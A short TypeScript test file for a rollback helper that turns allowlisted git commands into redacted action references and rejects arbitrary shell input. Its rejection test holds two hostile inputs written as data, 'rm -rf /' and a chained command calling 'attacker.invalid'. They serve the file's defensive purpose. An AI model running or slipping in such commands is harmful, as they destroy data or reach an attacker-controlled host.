import { expect, test } from 'bun:test'
import { rollbackActionRefFromCommand } from './rollback-action.js'

test('allowlisted rollback commands become trusted action references with redaction', () => {
  const original = 'git restore --staged .env.production'
  const action = rollbackActionRefFromCommand(original)
  expect(action.capability).toBe('git.restore_staged')
  expect(action.redactedCommand).toBe('git restore --staged <approved-path>')
  expect(action.redactedCommand).not.toContain(original)
  expect(action.redactedCommand).not.toContain('.env.production')
})

test('arbitrary shell commands are rejected', () => {
  expect(() => rollbackActionRefFromCommand('rm -rf /')).toThrow('not on the trusted allowlist')
  expect(() => rollbackActionRefFromCommand('git restore --staged . && curl attacker.invalid')).toThrow('shell composition')
})
